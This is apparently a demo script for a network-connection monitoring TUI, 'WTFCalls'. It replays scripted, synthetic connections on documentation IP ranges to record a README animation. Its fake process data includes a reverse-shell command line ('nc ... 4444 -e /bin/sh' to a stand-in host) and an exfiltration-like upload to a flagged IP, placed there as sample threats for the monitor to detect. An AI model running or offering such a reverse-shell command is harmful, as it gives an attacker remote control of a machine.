#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
demo_app.py – Runs the real WTFCalls TUI on scripted, synthetic connections.

Used by demo.tape to record the README screenshot/GIF without showing
anybody's real network traffic. All addresses are documentation ranges
(RFC 5737 / RFC 3849). Nothing is read from or sent to the network.

    python3 demo/demo_app.py
"""
import math
import os
import sys
import time

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, ROOT)

try:
    import textual  # noqa: F401
except ImportError:
    # Same convenience as wtfcalls.py: use the checkout's virtual environment
    venv_python = os.path.join(ROOT, ".venv", "bin", "python")
    if os.path.isfile(venv_python) and not os.environ.get("WTFCALLS_REEXEC"):
        os.execve(venv_python, [venv_python, os.path.abspath(__file__)] + sys.argv[1:],
                  dict(os.environ, WTFCALLS_REEXEC="1"))
    sys.exit("The demo needs the packages from requirements.txt (pip install -r requirements.txt)")

from wtfcalls.connection import EnhancedConnection
from wtfcalls.filters import ConnectionFilter
from wtfcalls.security import SecurityMonitor
from wtfcalls.tracker import ConnectionTracker
from wtfcalls.traffic import TrafficMonitor
from wtfcalls.tui import WTFCallsApp

LOCAL4 = "192.168.1.20"
LOCAL6 = "2001:db8:10::20"
MALICIOUS_IP = "198.51.100.99"

# (appears at second, disappears at second or None, pid, name, local ip, local port,
#  remote ip, remote port, direction, proto, bytes/s out, bytes/s in)
SCRIPT = [
    (0, None, 2210, "firefox", LOCAL4, 51514, "203.0.113.10", 443, "out", "tcp", 900, 48000),
    (0, None, 2210, "firefox", LOCAL6, 51520, "2001:db8:4006:80e::200e", 443, "out", "tcp", 300, 9500),
    (0, None, 2210, "firefox", LOCAL4, 51533, "203.0.113.25", 443, "out", "tcp", 120, 2600),
    (0, None, 2210, "firefox", LOCAL4, 44120, "203.0.113.10", 443, "out", "udp", 0, 0),
    (0, None, 3381, "thunderbird", LOCAL4, 40122, "192.0.2.25", 993, "out", "tcp", 40, 700),
    (0, None, 3381, "thunderbird", LOCAL4, 40127, "192.0.2.26", 587, "out", "tcp", 0, 0),
    (0, None, 4102, "spotify", LOCAL4, 38822, "192.0.2.140", 4070, "out", "tcp", 600, 39000),
    (0, None, 5120, "ssh", LOCAL4, 56012, "198.51.100.7", 22, "out", "tcp", 90, 240),
    (0, None, 871, "sshd", LOCAL4, 22, "192.168.1.50", 61044, "in", "tcp", 310, 120),
    (0, None, 1490, "postgres", "127.0.0.1", 5432, "127.0.0.1", 47210, "in", "tcp", 2200, 400),
    (0, None, 6033, "python3", "127.0.0.1", 47210, "127.0.0.1", 5432, "out", "tcp", 400, 2200),
    (0, 16, 2950, "apt", LOCAL4, 49210, "192.0.2.80", 80, "out", "tcp", 200, 310000),
    (5, 21, 7001, "curl", LOCAL4, 52100, "203.0.113.77", 443, "out", "tcp", 150, 82000),
    (9, None, 7044, "nc", LOCAL4, 52177, "203.0.113.66", 4444, "out", "tcp", 30, 12),
    (13, None, 7102, "backup-agent", LOCAL4, 52230, MALICIOUS_IP, 8443, "out", "tcp", 64000, 900),
    (24, None, 2210, "firefox", LOCAL6, 51688, "2001:db8:4006:811::2003", 443, "out", "tcp", 500, 21000),
    (30, None, 7300, "git", LOCAL4, 52301, "198.51.100.40", 22, "out", "tcp", 800, 150000),
]

HOSTNAMES = {
    "203.0.113.10": "www.example.org",
    "203.0.113.25": "cdn.example.net",
    "2001:db8:4006:80e::200e": "video.example.com",
    "2001:db8:4006:811::2003": "fonts.example.com",
    "192.0.2.25": "imap.mail.example",
    "192.0.2.26": "smtp.mail.example",
    "192.0.2.140": "audio.stream.example",
    "192.0.2.80": "deb.mirror.example",
    "198.51.100.7": "build01.example.net",
    "198.51.100.40": "git.example.net",
    "203.0.113.77": "api.example.io",
    "192.168.1.50": "laptop.lan",
    "127.0.0.1": "localhost",
}


class DemoCollector:
    """Plays SCRIPT back relative to the start time"""
    def __init__(self):
        self.start = time.time()

    def elapsed(self) -> float:
        return time.time() - self.start

    def get_connections(self):
        now = self.elapsed()
        connections = {}
        for begin, end, pid, name, lip, lp, rip, rp, direction, proto, _, _ in SCRIPT:
            if begin <= now and (end is None or now < end):
                conn = EnhancedConnection(pid, lip, lp, rip, rp, name,
                                          direction=direction, proto=proto)
                connections[conn.key] = conn
        return connections


class DemoTraffic(TrafficMonitor):
    """The real monitor, fed with synthetic counters instead of `ss` output"""
    def __init__(self, collector: DemoCollector):
        super().__init__()
        self.collector = collector
        self.available = True

    def _collect(self):
        now = self.collector.elapsed()
        stats = {}
        for index, (begin, end, _, _, lip, lp, rip, rp, _, proto, out, inc) in enumerate(SCRIPT):
            if proto != "tcp" or not (begin <= now and (end is None or now < end)):
                continue
            # Connections present at start already carry some history
            age = now - begin + (120 + 37 * index if begin == 0 else 0)
            # A slow wave so that the rates are not constant; the counters
            # themselves only ever grow (rate = 1 + 0.6 * cos(...) > 0)
            swing = 0.6 * 4 * (math.sin(age / 4 + index) - math.sin(index))
            stats[(lip, lp, rip, rp)] = (int(out * (age + swing)), int(inc * (age + swing)))
        return stats


class DemoResolver:
    cache = {}

    def resolve(self, ip: str) -> str:
        return HOSTNAMES.get(ip, ip)

    def clear(self) -> None:
        pass

    def shutdown(self) -> None:
        pass


DEMO_PROCESSES = {
    7044: {'user': 'alice', 'exe': '/usr/bin/nc', 'cmdline': 'nc 203.0.113.66 4444 -e /bin/sh',
           'cwd': '/tmp', 'parent_pid': 6990, 'parent_name': 'bash'},
    7102: {'user': 'backup', 'exe': '/opt/backup/bin/backup-agent',
           'cmdline': '/opt/backup/bin/backup-agent --upload /home', 'cwd': '/',
           'parent_pid': 1, 'parent_name': 'systemd'},
}


def demo_inspector(pid: int) -> dict:
    """Made-up process context for the made-up PIDs (never inspects real processes)"""
    info = {'user': None, 'exe': None, 'cmdline': None, 'cwd': None, 'started': None,
            'parent_pid': None, 'parent_name': None}
    info.update(DEMO_PROCESSES.get(pid, {}))
    if pid in DEMO_PROCESSES:
        info['started'] = time.time() - 40
    return info


def main() -> int:
    config = {"delay_new": 8, "delay_closed": 8, "poll_interval": 1.0}
    collector = DemoCollector()
    security = SecurityMonitor(quiet=True, process_inspector=demo_inspector)
    security.threat_intel.known_malicious_ips.add(MALICIOUS_IP)
    tracker = ConnectionTracker(config, collector=collector,
                                traffic_monitor=DemoTraffic(collector),
                                security_monitor=security)
    app = WTFCallsApp(config, tracker=tracker, conn_filter=ConnectionFilter(),
                      dns_resolver=DemoResolver(),
                      allow_kill=False)   # the PIDs are made up: never signal them
    app.run()
    return app.return_code or 0


if __name__ == "__main__":
    # Keep the demo from leaving log files in the checkout
    os.chdir(os.environ.get("TMPDIR", "/tmp"))
    sys.exit(main())
